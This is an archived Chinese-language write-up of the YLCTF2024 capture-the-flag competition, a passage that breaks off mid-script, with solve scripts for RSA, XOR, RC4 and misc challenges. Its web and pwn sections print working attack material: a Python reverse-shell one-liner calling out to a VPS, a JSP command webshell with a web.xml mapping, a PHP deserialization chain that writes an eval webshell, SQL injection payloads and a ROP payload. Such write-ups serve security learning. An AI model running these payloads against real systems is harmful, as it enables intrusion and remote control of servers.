---
title: YLCTF2024
author: 0raN9e
blog_name: 0raN9e's Blog
blog_url: https://blog.0ran9e.cn/
source_url: https://blog.0ran9e.cn/posts/ctf/ylctf2024
published_at: '2024-10-17'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- ctf
summary: 前言:总排23，新生赛道11 Round 1 crypto [round1]BREAK e有范围，由于e的范围不算大，可以进行爆破得到e，求出d,解出flag from Crypto.Util.number import *
  from gmpy2 import invert, gcd p = 1122018125924...
license: 版权归原作者所有
content_hash: sha256:1ab97b97fdf3b5fed40661b93e0bd328510e392bfedcfc2df40b4c9213ca13ac
---

> **原文标题**：YLCTF2024
> **作者 / 博客**：0raN9e（[0raN9e's Blog](https://blog.0ran9e.cn/)）
> **原文链接**：<https://blog.0ran9e.cn/posts/ctf/ylctf2024>
> **发布日期**：2024-10-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

前言:总排23，新生赛道11

### Round 1

#### crypto

##### [round1]BREAK

e有范围，由于e的范围不算大，可以进行爆破得到e，求出d,解出flag

```python
from Crypto.Util.number import *
from gmpy2 import invert, gcd

p = 112201812592436732390795120344111949417282805598314874949132199714697698933980025001138515893011073823715376332558632580563147885418631793000008453933543935617128269371275964779672888059389120797503550397834151733721290859419396400302434404551112484195071653351729447294368676427327217463094723449293599543541
q = 177020901129489152716203177604566447047904210970788458377477238771801463954823395388149502481778049515384638107090852884561335334330598757905074879935774091890632735202395688784335456371467073899458492800214225585277983419966028073512968573622161412555169766112847647015717557828009246475428909355149575012613
c = 2924474039245207571198784141495689937992753969132480503242933533024162740004938423057237165017818906240932582715571015311615140080805023083962661783117059081563515779040295926885648843373271315827557447038547354198633841318619550200065416569879422309228789074212184023902170629973366868476512892731022218074481334467704848598178703915477912059538625730030159772883926139645914921352787315268142917830673283253131667111029720811149494108036204927030497411599878456477044315081343437693246136153310194047948564341148092314660072088671342677689405603317615027453036593857501070187347664725660962477605859064071664385456

n = p * q

phi = (p - 1) * (q - 1)

def generate_primes(start, end):
    primes = []
    for num in range(start, end + 1):
        if isPrime(num):
            primes.append(num)
    return primes

for e in generate_primes(55555, 66666):
    if gcd(e, phi) == 1:
        try:
            d = invert(e, phi)
            m = pow(c, d, n)

            flag = long_to_bytes(m).decode('utf-8')
            print(f"找到 e = {e}, 解密后的 flag: {flag}")
            break
        except ZeroDivisionError:
            continue  # 如果 invert 失败，则继续尝试下一个 e
        except UnicodeDecodeError:
            continue  # 如果解码失败，则继续尝试下一个 e

# YLCTF{fbb6186c-6603-11ef-ba80-deb857dc15be}
```

##### [round1]signrsa

RSA 模数 n1 和 n2 之间有公因子 q，从而使得可以分别对这两个模数进行分解，然后使用对应的私钥对密文进行解密，通过共模攻击解密

```python
import gmpy2
from Crypto.Util.number import *
n1 = 18674375108313094928585156581138941368570022222190945461284402673204018075354069827186085851309806592398721628845336840532779579197302984987661547245423180760958022898546496524249201679543421158842103496452861932183144343315925106154322066796612415616342291023962127055311307613898583850177922930685155351380500587263611591893137588708003711296496548004793832636078992866149115453883484010146248683416979269684197112659302912316105354447631916609587360103908746719586185593386794532066034112164661723748874045470225129298518385683561122623859924435600673501186244422907402943929464694448652074412105888867178867357727
n2 = 20071978783607427283823783012022286910630968751671103864055982304683197064862908267206049336732205051588820325894943126769930029619538705149178241710069113634567118672515743206769333625177879492557703359178528342489585156713623530654319500738508146831223487732824835005697932704427046675392714922683584376449203594641540794557871881581407228096642417744611261557101573050163285919971711214856243031354845945564837109657494523902296444463748723639109612438012590084771865377795409000586992732971594598355272609789079147061852664472115395344504822644651957496307894998467309347038349470471900776050769578152203349128951
e = 65537
q = gmpy2.gcd(n1,n2)
print(q)
# 10210039189276167395636779557271057346691950991057423589319031237857569595284598319093522326723650646963251941930167018746859556383067696079622198265424441

p1 = n1 // q
p2 = n2 // q

d1 = gmpy2.invert(e,(q-1)*(p1-1))
d2 = gmpy2.invert(e,(q-1)*(p2-1))

c = 17087345023822081623891751423634072935359933429883025338799316908134539732911987403379813791051721409025872046014445468757120127961953783792146805906255385927316168869306218712056692227481252348951991457948040258007096536015704568840248330993815252823424627958278346871867901249369170134106070695916355118499922945313335801615652226556995849239616859826762866841805915253356402366997693599487016453619500217382302173033771577307792501865322742699412806457301297719922487797626724702793650939979227432331932830374740050145956182452965260035182810782721888226896944881610943610565496963461471122317296063535420461202109
m = pow(c,d2,n2)
m = pow(m,d1,n1)
print(long_to_bytes(m))
# b'YLCTF{6567543c-e55b-4563-96ea-e7412e6834c2}\n'
```

##### [round1]ezrsa

也是类共模攻击

```python
from Crypto.Util.number import long_to_bytes, inverse
from math import gcd

hint = 74749248594786596691182255254760227675255640419811402596325257219264047909491854266322448991637721043565574231631858096560042784343181104155107927958136483921037567399591407065870395299938514992590953052021824859260647798407649617552126176876304021384535351268838294566489926141346712140945311688664783400430
n = 146150746308368977558105420785404636106107297097656606561134260305844960246816673265377081884447744494438593580830134146856713782255534506122943914554490808124199966427121519694676728571857729213721192818898378912680306144869946238782714021401494162427357692727211780506245166118326256365562777182481342235649
c = 12817272835509631426126672293486991243028800172545793296231214648592002361121076145968763436527652893903622692932403498323802323146995559960945697843044017192966527560462131618029760025950956635249851792561073659666145624864040328809279977987225518572316396679320621448299428750551755789817002220213790188515
e = 65537

p = gcd(pow(20240918, e, n) - hint, n)
q = n // p

d = inverse(e, (p - 1) * (q - 1))
flag = long_to_bytes(pow(c, d, n))

print(flag)
# b'YLCTF{12f142fc-351d-486f-aaa6-b64ebf3e7bdf}\n'
```

##### [round1]r(A)=3

典型的矩阵问题，进行交互循环300次得到flag

```python
from pwn import *
import numpy as np

p = remote('challenge.yuanloo.com', 23115)

for attempt in range(300):
    try:
        print(f"Attempt {attempt + 1}...")

        line = p.recvuntil(":".encode())
        print(f"Received: {line.decode().strip()}")

        line = p.recvuntil("x=".encode())
        equation_str = line.decode().strip()
        print(f"Received: {equation_str}")

        equations = equation_str.split("\n")
        A = []
        B = []

        for i, eq in enumerate(equations):
            if i == len(equations) - 1:  # 忽略最后一行
                continue
            left, right = eq.split("=")
            B.append(float(right.strip()))

            # 提取系数
            coefficients = [0, 0, 0]  # 对应 x, y, z 的系数
            for term in left.split("+"):
                term = term.strip()
                if "x" in term:
                    coefficients[0] = float(term.split("*")[0]) if "*" in term else 1.0
                elif "y" in term:
                    coefficients[1] = float(term.split("*")[0]) if "*" in term else 1.0
                elif "z" in term:
                    coefficients[2] = float(term.split("*")[0]) if "*" in term else 1.0

            A.append(coefficients)

        A = np.array(A)
        B = np.array(B)

        solution = np.linalg.solve(A, B)

        p.sendline(str(int(solution[0])))
        print(f"{solution[0]}")
        line = p.recvuntil("y=".encode())
        print(f"Received: {line.decode().strip()}")
        p.sendline(str(int(solution[1])))
        print(f"{solution[1]}")
        line = p.recvuntil("z=".encode())
        print(f"Received: {line.decode().strip()}")
        p.sendline(str(int(solution[2])))
        print(f"{solution[2]}")

    except Exception as e:
        print(f"Attempt {attempt + 1} failed: {e}")

p.interactive()
```

##### [round1]threecry

参考文章https://blog.csdn.net/luochen2436/article/details/131948093

```python
import gmpy2
from Crypto.Util.number import long_to_bytes

e = 0xe18e
crypto05= 16623038441079077059861502314553840945014390827451667324209537222817794990697456726185616589892380248771957751215156366431853682717356212256182541599038824352426429058283605462766315213017886613935143369630579915129950428539117781616821575904280675596170305716041161748779293269633614559889401304768245038227061
crypto03= 7370478569029817135349016311298954172270465460003018672225010525611372855698643108316167758095660953716705265165460646442696451806405620591202977137450538604803993325516057226246866037605963589652887018894515430484657967483718879717967258257252134148706147029651520914313120373591263784166639605955378617102045
number1 = 6035830951309638186877554194461701691293718312181839424149825035972373443231514869488117139554688905904333169357086297500189578624512573983935412622898726797379658795547168254487169419193859102095920229216279737921183786260128443133977458414094572688077140538467216150378641116223616640713960883880973572260683
number2 = 20163906788220322201451577848491140709934459544530540491496316478863216041602438391240885798072944983762763612154204258364582429930908603435291338810293235475910630277814171079127000082991765275778402968190793371421104016122994314171387648385459262396767639666659583363742368765758097301899441819527512879933947

a_near = gmpy2.iroot(number2//325,2)[0]
while number2 % gmpy2.next_prime(13*a_near)!=0:
    a_near = gmpy2.next_prime(a_near)
p = gmpy2.next_prime(13*a_near)
q = number2//p
phi = (p-1)*(q-1)
t = gmpy2.gcd(e, phi)
d = gmpy2.invert(e // t, phi)
m2 = gmpy2.iroot(pow(crypto05, d, number2), t)[0]
flag2 = long_to_bytes(m2)

d1 = gmpy2.invert(number1, phi)
m1 = pow(crypto03, d1, number2)
flag1 = long_to_bytes(m1)
print(flag1 + flag2)
# b'YLCTF{8d547f68-f394-4254-9ada-2dc306862b66}\n'
```

#### Misc

##### [签到] 打卡小能手

![打卡小助手](./images/01.webp)

##### [Round 1] hide_png

给的图片用stegsolve来看，有点模糊但是可以看看

![hide_png](./images/02.webp)

flag没存忘了

##### [Round 1] pngorzip

![pngorzip](./images/03.webp)

save bin形式得到zip，010去掉114514????后面的冗杂内容进行掩码攻击得到giao，解压得到flag

YLCTF{d359d6e4-740a-49cf-83eb-5b0308f09c8c}

##### [Round 1] plain_crack

尝试再写个压缩包进行明文攻击

```python
import zipfile
import os

def create(files, zfile):
    # 创建一个新的 ZIP 文件
    with zipfile.ZipFile(zfile, 'w') as zipf:
        for file in files:

            zipf.write(file, os.path.basename(file), compress_type=zipfile.ZIP_DEFLATED)

if __name__ == '__main__':
    files = ['build.py']
    zfile = 'crack2.zip'
    create(files, zfile)
```

pyadminzip我本地的轮子有问题就用了zipfile需要测试几次才可以进行明文攻击，等待几分钟直接解压里面有flag.docx，docx也是一种zip文件形式，改成zip里面有个图片得到flag

![crack](./images/04.webp)

##### [Round 1] trafficdet

是个ai模型分析，把要求告诉chatgpt上传对应的文件然后叫他按形式写出解密脚本就可以了

```python
import pandas as pd
from sklearn.model_selection import train_test_split
from sklearn.ensemble import RandomForestClassifier
from sklearn.metrics import accuracy_score

def load_and_preprocess_data(train_file, test_file):
    # Load training data
    train_data = pd.read_csv(train_file)
    train_data = train_data.dropna()

    # Separate features and labels
    X = train_data.drop(columns=['Label'])
    y = train_data['Label']

    # Load test data
    test_data = pd.read_csv(test_file)

    return X, y, test_data

def train_model(X_train, y_train, n_estimators=100, random_state=42):
    model = RandomForestClassifier(n_estimators=n_estimators, random_state=random_state)
    model.fit(X_train, y_train)
    return model

def evaluate_model(model, X_val, y_val):
    y_pred = model.predict(X_val)
    accuracy = accuracy_score(y_val, y_pred)
    print(f'Model Accuracy: {accuracy:.2f}')
    return y_pred

def make_predictions(model, X_test):
    return model.predict(X_test)

def save_results(predictions, output_file):
    result = pd.DataFrame({'Label': predictions})
    result.index += 1  # Start index at 1
    result.index.name = 'id'  # Rename index to 'id'
    result.to_csv(output_file, index=True)  # Ensure the index is saved

if __name__ == "__main__":
    # Load and preprocess data
    X, y, test_data = load_and_preprocess_data('train.csv', 'test.csv')

    # Split the training data into training and validation sets
    X_train, X_val, y_train, y_val = train_test_split(X, y, test_size=0.1, random_state=42)

    # Train the model
    model = train_model(X_train, y_train)

    # Evaluate the model
    evaluate_model(model, X_val, y_val)

    # Make predictions on the test data
    test_preds = make_predictions(model, test_data)

    # Save the results
    save_results(test_preds, 'result.csv')
```

##### [Round 1] whatmusic

可以发现password单独解压，010研究是图片逆转写个脚本

```python
with open('password','rb') as f:
   with open('flag','wb') as g:
      g.write(f.read()[::-1])
```

然后导入010改文件尾，得到图片，然后还需要镜像一下，再进行在线网站的镜像处理得到password，然后进行解压

![result](./images/05.png)

然后就没有思路了，给了hint也看不懂，信息收集后发现

![music1](./images/06.webp)

死去的记忆痛击我，在今年的iscc里面就有一题是github上面的lyra项目转音频得到wav的题目，主要是要搭建环境，我这里用了香港的vps搭建版本ubuntu20,参考文章[Lyra编码器基础环境搭建_lyra dajian-CSDN博客](https://blog.csdn.net/qq_36959443/article/details/116136965)

![music2](./images/07.webp)

环境构造搭好之后用xftp传入文件然后得到wav,多听几遍得到了flag

![music3](./images/08.webp)

#### Pwn

##### [Round 1] giaopwn

![giaopwn](./images/09.webp)

有nx保护

vuln有溢出点，查一下是有system和cat flag的

![giaopwn2](./images/10.webp)

![giao](./images/11.webp)

利用寄存器rbi放入地址

```python
from pwn import *
p = remote("challenge.yuanloo.com",44805)

payload= b'a'*(0x28)+p64(0x400743)+p64(0x601048)+p64(0x4006D2)
p.sendline(payload)
p.interactive()
```

![giao1](./images/12.webp)

#### Re

##### [round1]xor

简单测试一下发现有upx，脱壳一下

![xor](./images/13.webp)

分析一下简单的异或直接gpt梭个脚本

```python
encrypted_bytes = [
    0x45, 0x50, 0x5f, 0x48, 0x5A, 0x67, 0x25, 0x2F,
    0x7E, 0x7D, 0x79, 0x29, 0x7A, 0x7D, 0x31, 0x7D,
    0x29, 0x7D, 0x2E, 0x31, 0x28, 0x7D, 0x28, 0x2B,
    0x31, 0x25, 0x2A, 0x25, 0x2D, 0x31, 0x2B, 0x79,
    0x2A, 0x2B, 0x29, 0x2B, 0x29, 0x79, 0x28, 0x2A,
    0x2F, 0x29, 0x61, 0x1C
]

# 解密函数
def decrypt(encrypted_bytes):
    decrypted_bytes = []
    for byte in encrypted_bytes:
        decrypted_byte = byte ^ 0x1C
        decrypted_bytes.append(decrypted_byte)
    return decrypted_bytes

decrypted_values = decrypt(encrypted_bytes)
decrypted_string = ''.join(chr(b) for b in decrypted_values)
print(decrypted_string)
```

##### [round1]ezgo

ida看一下加密逻辑

![ezgo](./images/14.webp)

```python
encrypted_bytes = [
    108, 122, 116, 108, 127, 65, 94, 90, 12, 15,
    15, 120, 113, 118, 110, 34, 115, 112, 36, 101,
    125, 46, 121, 47, 96, 119, 119, 53, 101, 127,
    50, 101, 96, 100, 110, 59, 109, 57, 98, 56,
    57, 56, 34
]

def decrypt(encrypted):
    decrypted = []
    for i, byte in enumerate(encrypted):
        decrypted_byte = byte ^ (i + 53)
        decrypted.append(decrypted_byte)
    return bytes(decrypted)

decrypted_bytes = decrypt(encrypted_bytes)
print(decrypted_bytes.decode('utf-8', errors='ignore'))
```

##### [round1]xorplus

ida打开分析一下是rc4的加密逻辑，没学会，一股脑把加密逻辑扔给claude帮我解密，出脚本

```python
def rc4_init(key):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + ord(key[i % len(key)]) + 1300) % 256
        S[i], S[j] = S[j], S[i]
    return S

def rc4_crypt(S, data):
    i = j = 0
    result = []
    for byte in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        k = S[(S[i] + S[j]) % 256]
        result.append(((byte - 20) & 0xFF) ^ k)
    return bytes(result)

def main():
    key = "welcometoylctf"
    encrypted_data = [0x91, 0x86, 0x1b, 0x2d, 0x9e, 0x6f, 0x57, 0x5d, 0x44, 0xec, 0xa3, 0x9f, 0xcd, 0x89, 0x22, 0x65,
                      0x3b, 0xa3, 0x60, 0x2d, 0x80, 0x54, 0x78, 0x67, 0x6c, 0x4e, 0x81, 0x53, 0x4d, 0x26, 0x8, 0x96,
                      0x84, 0x46, 0x29, 0xc5, 0xb4, 0x7e, 0x29, 0xc5, 0xb9, 0x87, 0xa6]

    S = rc4_init(key)
    decrypted = rc4_crypt(S, encrypted_data)

    print("Decrypted message:", decrypted.decode('ascii'))

if __name__ == "__main__":
    main()
```

##### [round 1]calc

分析解密的源码

```c
#include<stdio.h>
#include<math.h>
#include<string.h>
#include<stdlib.h>

typedef struct Stack {
    double* low;
    int size;
    double* top;
} stack;

void init(stack* s) {
    s->size = 100;
    s->low = (double*)malloc((sizeof(double)) * 100);
    s->top = s->low;
}

void push(stack* s, double e) {
    *(s->top) = e;
    s->top++;
}

void pop(stack* s, double* e) {
    s->top--;
    *e = *(s->top);
}

int main() {
    setbuf(stdin, 0);
    setbuf(stdout, 0);
    stack s;
    double e, d;
    char ch;
    double d, e;
    init(&s);
    char num[100];
    int i = 0;

    puts("input data, end of '#'");
    scanf("%c", &ch);

    while (ch != '#') {
        while (ch >= '0' && ch <= '9') {
            num[i] = ch;
            i++;
            scanf("%c", &ch);
        }

        if (ch == ' ') {
            num[i] = '\0';
            d = atof(num);
            push(&s, d);
            i = 0;
        } else {
            switch (ch) {
                case '+':
                    pop(&s, &d);
                    pop(&s, &e);
                    push(&s, e + d);
                    break;
                case '-':
                    pop(&s, &d);
                    pop(&s, &e);
                    push(&s, e - d);
                    break;
                case '*':
                    pop(&s, &d);
                    pop(&s, &e);
                    push(&s, e * d);
                    break;
                case '/':
                    pop(&s, &d);
                    pop(&s, &e);
                    push(&s, e / d);
                    break;
            }
        }

        scanf("%c", &ch);

        if (d == 125) {
            printf("%s", getenv("GZCTF_FLAG"));
        }
    }

    return 0;
}
```

程序使用逆波兰表示法（Reverse Polish Notation，RPN）进行计算。当栈顶的值达到 125 时，程序会输出 GZCTF_FLAG。

在栈顶产生值 125。所以能在栈顶产生 125 的 RPN 表达应该是有效的输入

```markdown
5 5 * 5 * #
```

尝试了一些其他的没有成功这个是成功的

#### Web

##### [Round 1] Disal

看不出东西，看看robots.txt，有提示去f1ag.php

```php
<?php
show_source(__FILE__);
include("flag_is_so_beautiful.php");
$a=@$_POST['a'];
$key=@preg_match('/[a-zA-Z]{6}/',$a);
$b=@$_REQUEST['b'];

if($a>999999 and $key){
    echo $flag1;
}
if(is_numeric($b)){
    exit();
}
if($b>1234){
    echo $flag2;
}
?>
```

a是匹配是否有六个字母，b是大于这个数就行函数构造绕过就行

```python
import requests
url = 'http://challenge.yuanloo.com:21836/f1ag.php'
payload = {
    'a': '1000000eeeeee',
    'b': '1235abc'
}
response = requests.post(url, data=payload)
print(response.text)
```

##### [Round 1] shxpl

测试一下常见的ls和cat都被禁用了，这里空格用%09进行绕过，联合查询一下

![shxpl1](./images/15.webp)

然后执行cat /flag 参照上面的内容

![shxpl2](./images/16.webp)

##### [Round 1] Injct

简单测了一下是xss还是ssti，发现是flask的模板注入，测试一下常见的花括号被禁了，用fenjing看看内容

```bash
python -m fenjing crack --url http://challenge.yuanloo.com:25882/greet --inputs name --method POST
```

![Injct1](./images/17.webp)

可以shell到但是试了常见的命令不能成功

![Injct2](./images/18.webp)

考虑到这是python写的网站，用弹个shell给我的vps,成功拿到shell得到flag

```bash
python3 -c 'import socket, subprocess, os; s=socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.connect(("8.130.42.113", 5566)); [os.dup2(s.fileno(), i) for i in (0, 1, 2)]; subprocess.call(["/bin/sh", "-i"])'
```

![shxpl3](./images/19.webp)

##### [Round 1] TOXEC(复现)

测试了一下发现上传jsp文件会直接杀掉，又dirsearch扫了一下发现在`WEB-INF`有大量的404回显，猜测可能和羊城杯的题目相似(虽然我没写bushi),先上传一个shell.xml,是jsp的回显马

先上传这个，bp抓包改一下文件名

```xml
<% if(request.getParameter("cmd")!=null){
    java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream();
    int a = -1;
    byte[] b = new byte[2048];
    out.print("<pre>");
    while((a=in.read(b))!=-1){
        out.print(new String(b));
    }
    out.print("</pre>");
}

%>
```

![TOXEC](./images/20.webp)

然后再上传下面这个也需要改成对应的文件格式将上面的xml解析成jsp，传入马

```xml
<?xml version="1.0" encoding="UTF-8"?>
<web-app xmlns="http://xmlns.jcp.org/xml/ns/javaee"
        xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
        xsi:schemaLocation="http://xmlns.jcp.org/xml/ns/javaee http://xmlns.jcp.org/xml/ns/javaee/web-app_4_0.xsd" version="4.0">
    <servlet>
        <servlet-name>exec</servlet-name>
        <jsp-file>/WEB-INF/shell.xml</jsp-file>
        <load-on-startup>1</load-on-startup>
    </servlet>
    <servlet-mapping>
        <servlet-name>exec</servlet-name>
        <url-pattern>/orange</url-pattern>
    </servlet-mapping>
</web-app>
```

最后的结果如下

![TOXEC1](./images/21.webp)

##### [Round 1] pExpl(复现)

先上源码

```php
<?php
error_reporting(0);

class FileHandler {
    private $fileHandle;
    private $fileName;

    public function __construct($fileName, $mode = 'r') {
        $this->fileName = $fileName;
        $this->fileHandle = fopen($fileName, $mode);
        if (!$this->fileHandle) {
            throw new Exception("Unable to open file: $fileName");
        }
        echo "File opened: $fileName\n";
    }

    public function readLine() {
        return fgets($this->fileHandle);
    }

    public function writeLine($data) {
        fwrite($this->fileHandle, $data . PHP_EOL);
    }

    public function __destruct() {
        if (file_exists($this->fileName) &&!empty($this->fileHandle)) {
            fclose($this->fileHandle);
            echo "File closed: {$this->fileName}\n";
        }
    }
}

class User {

    private $userData = [];

    public function __set($name, $value) {
        if ($name == 'password') {
            $value = password_hash($value, PASSWORD_DEFAULT);
        }
        $this->userData[$name] = $value;
    }

    public function __get($name) {
        return $this->userData[$name] ?? null;
    }

    public function __toString() {
        if(is_string($this->params) && is_array($this->data) && count($this->data) > 1){
            call_user_func($this->data,$this->params);
        }
        return "Hello";
    }

    public function __isset($name) {
        return isset($this->userData[$name]);
    }
}

class Logger {
    private $logFile;
    private $lastEntry;

    public function __construct($logFile = 'application.log') {
        $this->logFile = $logFile;
    }

    private function log($level, $message) {
        $this->lastEntry = "[" . date("Y-m-d H:i:s") . "] [$level] $message" . PHP_EOL;

        file_put_contents($this->logFile, $this->lastEntry, FILE_APPEND);
    }

    public function setLogFile($logFile) {
        $this->logFile = $logFile;
    }

    public function clearOldLogs($daysToKeep = 30) {
        $files = glob("*.log");
        $now = time();
        foreach ($files as $file) {
            if (is_file($file)) {
                if ($now - filemtime($file) >= 60 * 60 * 24 * $daysToKeep) {
                    unlink($file);
                }
            }
        }
    }

    public function __call($name, $arguments) {

        $validLevels = ['info', 'warning', 'error', 'debug'];
        if (in_array($name, $validLevels)) {
            $this->log(strtoupper($name), $arguments[0]);
        } else {
            throw new Exception("Invalid log level: $name");
        }
    }

    public function __invoke($message, $level = 'INFO') {
        $this->log($level, $message);
    }
}

if(isset($_GET['exp'])) {
    if(preg_match('/<\?php/i',$_GET['exp'])){
        exit;
    }
    $exp = unserialize($_GET['exp']);
    throw new Exception("Test!");
} else {
    highlight_file(__FILE__);
}
```

```php
    if(preg_match('/<\?php/i',$_GET['exp'])){
        exit;
    }
    $exp = unserialize($_GET['exp']);
    throw new Exception("Test!");
```

根据这里可以使用php的短标签，`throw new Exception("Test!");`可以利用GC机制进行绕过,简单的来说就用构造数组进行绕过

再分析一下上面的pop链

```php
public function __destruct() {
        if (file_exists($this->fileName) &&!empty($this->fileHandle)) {
            fclose($this->fileHandle);
            echo "File closed: {$this->fileName}\n";
        }
    }
```

`echo`可以触发`__toString`魔术

```
public function __toString() {
        if(is_string($this->params) && is_array($this->data) && count($this->data) > 1){
            call_user_func($this->data,$this->params);
        }
        return "Hello";
    }
```

`call_user_func` 函数用于回调构造，不能直接触发命令执行，由于有参数限制，也不能直接调用，可以尝试构造不存在的函数以此来触发`__call`魔术

```php
public function __call($name, $arguments) {

        $validLevels = ['info', 'warning', 'error', 'debug'];
        if (in_array($name, $validLevels)) {
            $this->log(strtoupper($name), $arguments[0]);//调用 log 方法，传递日志级别（转换为大写）和第一个参数 $arguments[0]，这通常是要记录的消息。
        } else {
            throw new Exception("Invalid log level: $name");
        }
    }
```

需要调用到 `array` 中的一个，然后在触发文件写入，构造exp

```php
<?php
class FileHandler {
    private $fileHandle;
    private $fileName;

    public function __construct($fileName) {
        $this->fileName = $fileName;
    }
}
class User {
    private $userData = [];
}
class Logger {
    private $logFile;
    private $lastEntry;

    public function __construct($logFile) {
        $this->logFile = $logFile;
    }
}
// 创建 Logger 对象
$c = new Logger("/var/www/html/1.php");
// 创建 User 对象
$b = new User();
// 为 User 对象的属性赋值
$b->data = [$c, "info"];
$b->params = '<?=@eval($_POST[1]);?>';
// 创建 FileHandler 对象，传入 User 对象
$a = new FileHandler($b);
// 序列化并替换特定字符串
$a1 = array($a, null);
$s = serialize($a1);
$s = str_replace('1;N', '0;N', $s);
// 输出 URL 编码后的字符串
echo urlencode($s);
?>
```

![pexpl](./images/22.webp)

##### [Round 1] sInXx(复现)

这题在写的时候一直没找到注入点，跟着复现一下

```bash
search=juan79%27%09and%09(1=1)%23
```

这个是有回显的，看下面的

```bash
search=juan79%27%09and%09(1=2)%23
```

这个就是无回显的

然后接着继续测试一下

```bash
search=juan79%27%09union%09select%091,2,3,4%23
```

测试发现`,`应该被过滤了，可以用别名进行查询

```bash
search=1'%09UNION%09SELECT%09*%09FROM%09((SELECT%091)A%09join%09(SELECT%091)B%09join(SELECT%091)C%09join%09(SELECT%091)D%09join%09(SELECT%091)E)#
```

继续测(不是MySQL的数据库，而是sql sever的数据库)

`sys.schema_table_statistics_with_buffer` 是一个系统表，通常在 SQL Server 中存在，包含关于表的统计信息。

```bash
search=1'%09UNION%09SELECT%09*%09FROM%09((SELECT%09GROUP_CONCAT(TABLE_NAME)FROM%09sys.schema_table_statistics_with_buffer%09WHERE%09TABLE_SCHEMA=DATABASE())A%09join%09(SELECT%091)B%09join(SELECT%091)C%09join%09(SELECT%091)D%09join%09(SELECT%091)E)#
```

![sInXx](./images/23.webp)

继续往下测

```bash
search=1'%09UNION%09SELECT%09*%09FROM%09((SELECT%09`2`%09FROM%09(SELECT%09*%09FROM%09((SELECT%091)a%09JOIN%09(SELECT%092)b)%09UNION%09SELECT%09*%09FROM%09DataSyncFLAG)p%09limit%092%09offset%091)A%09join%09(SELECT%091)B%09join(SELECT%091)C%09join%09(SELECT%091)D%09join%09(SELECT%091)E)#
```

最后得到了flag这个数据库没怎么遇见过涨知识了,

还有一道java我最近刚开始学，先不复现了。

### Round 2

#### crypto

##### [Round 2] ezAES

key和iv需要进行填充，得到字符串只会输入靶场得到flag

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def adjust_bytes(data, size):
    return data[:size].ljust(size, b'\0')

# Adjust key and IV to be exactly 16 bytes
key = adjust_bytes(b'YLCTF-CRYPTO', 16)
iv = adjust_bytes(b'YLCTF-IV', 16)

print("Key:", key)
print("IV:", iv)

# The encrypted data
encrypted_data = b'\xed\x1d]\xe6p\xb7\xfa\x90/Gu\xf4\xe2\x96\x84\xef90\x92e\xb4\xf8]"\xfc6\xf8\x8cS\xe9b\x19'

# Create the AES cipher object
cipher = AES.new(key, AES.MODE_CBC, iv)

# Decrypt the data
decrypted_data = cipher.decrypt(encrypted_data)

# Remove padding
try:
    unpadded_data = unpad(decrypted_data, AES.block_size)
    # Convert to string
    flag = unpadded_data.decode('utf-8')
    print("Decrypted flag:", flag)
except ValueError as e:
    print("Decryption failed. Error:", str(e))
    print("Raw decrypted data:", decrypted_data)
```

##### [Round 2] ancat(三血)

通过反 Arnold 变换对图像进行解码

```python
import cv2
import numpy as np

def arnold_decode(image, shuffle_times, a, b):

    decode_image = np.zeros(shape=image.shape, dtype=np.uint8)
    h, w = image.shape[0], image.shape[1]
    N = h  # Assuming square image, otherwise use min(h, w)

    for _ in range(shuffle_times):
        for x in range(h):
            for y in range(w):
                new_x = ((a*b+1)*x + (-b)*y) % N
                new_y = (-a*x + y) % N
                decode_image[new_x, new_y, :] = image[x, y, :]
        image = np.copy(decode_image)

    cv2.imwrite('de_flag.png', decode_image, [int(cv2.IMWRITE_PNG_COMPRESSION), 0])
    return decode_image

# Usage
img = cv2.imread('en_flag.png')
decoded_img = arnold_decode(img, 3, 6, 9)
```

##### [Round 2] hhhhhash(二血)

通过 RSA 加密和解密的操作，生成一个由 `2` 和 `3` 相关的预映像。该预映像是由两个固定值 `2` 和 `3`，以及它们加密后异或的解密结果组成的字符串。

```python
from Crypto.Util.number import inverse

# 给定的 RSA 参数
N = 24187393262220937846390501443742832858626434119009614437585110078354058452015513549456536194956883531427150348615517313864237793745207153851247294085645697596388459039963846522372296585446089302800483043022329465803710493794211051569707438274254451965191340677881575500674368344178840546343108889174677894222885416258598492663798090390503785098514218961277236306118846673370386248291600553097856252637702622367340613301550171775336709322733018489345819827313673171715980174821509418454309036717777663660169340209676530313209371349708592854940984111594670893579387030559835418881208057159859916049414143236495356055079
e = 65537

# 计算 c = pow(2, e, N) ^ pow(3, e, N)
c = pow(2, e, N) ^ pow(3, e, N)

# 计算 phi 和 d
phi = N - 1  # 注意：这个假设只在 N 是梅森素数时成立
d = inverse(e, phi)

# 计算 x
x = pow(c, d, N)

# 将结果转换为字节并编码为十六进制
b0 = (2).to_bytes(256, 'big').hex()
b1 = (3).to_bytes(256, 'big').hex()
b2 = x.to_bytes(256, 'big').hex()

# 组合最终的 preimage
preimage = b0 + b1 + b2

print("Calculated preimage:")
print(preimage)
```

##### [Round 2] rand(一血)

参考[ASIS2023 Crypto - 知乎 (zhihu.com)](https://zhuanlan.zhihu.com/p/659030157)

```python
from pwn import *
import re

p = remote('challenge.yuanloo.com', 46464)

for _ in range(400):  # 本地测试不知道要多少轮，直接拉到400得到flag会自己断的
    line = p.recvuntil("\n".encode())
    line_decoded = line.decode()
    print(line_decoded)  # 打印解码后的内容

    numbers = re.findall(r'\d+', line_decoded)
    if numbers:
        p_value = int(numbers[0])
        g = p_value - 4
        print("p =", p_value)

        line = p.recvuntil("g:".encode())
        print(line.decode())

        p.sendline(str(g).encode())
        print("g =", g)

        line = p.recvuntil(":".encode())
        print(line.decode())

        x = 2
        y = p_value - 2
        p.sendline(f"{x},{y}".encode())
        print(f"Sending: {x},{y}")

p.interactive()
```

#### Misc

##### [Round 2] IMGAI(三血)

和iscc 2024的re题有点相似，也是需要识别图片转得知文字，利用模型得到答案

```python
from pwn import *
import torch
import torch.nn as nn
from torchvision import transforms
from PIL import Image
import numpy as np
import re
class MNISTCNN(nn.Module):
    def __init__(self):
        super(MNISTCNN, self).__init__()
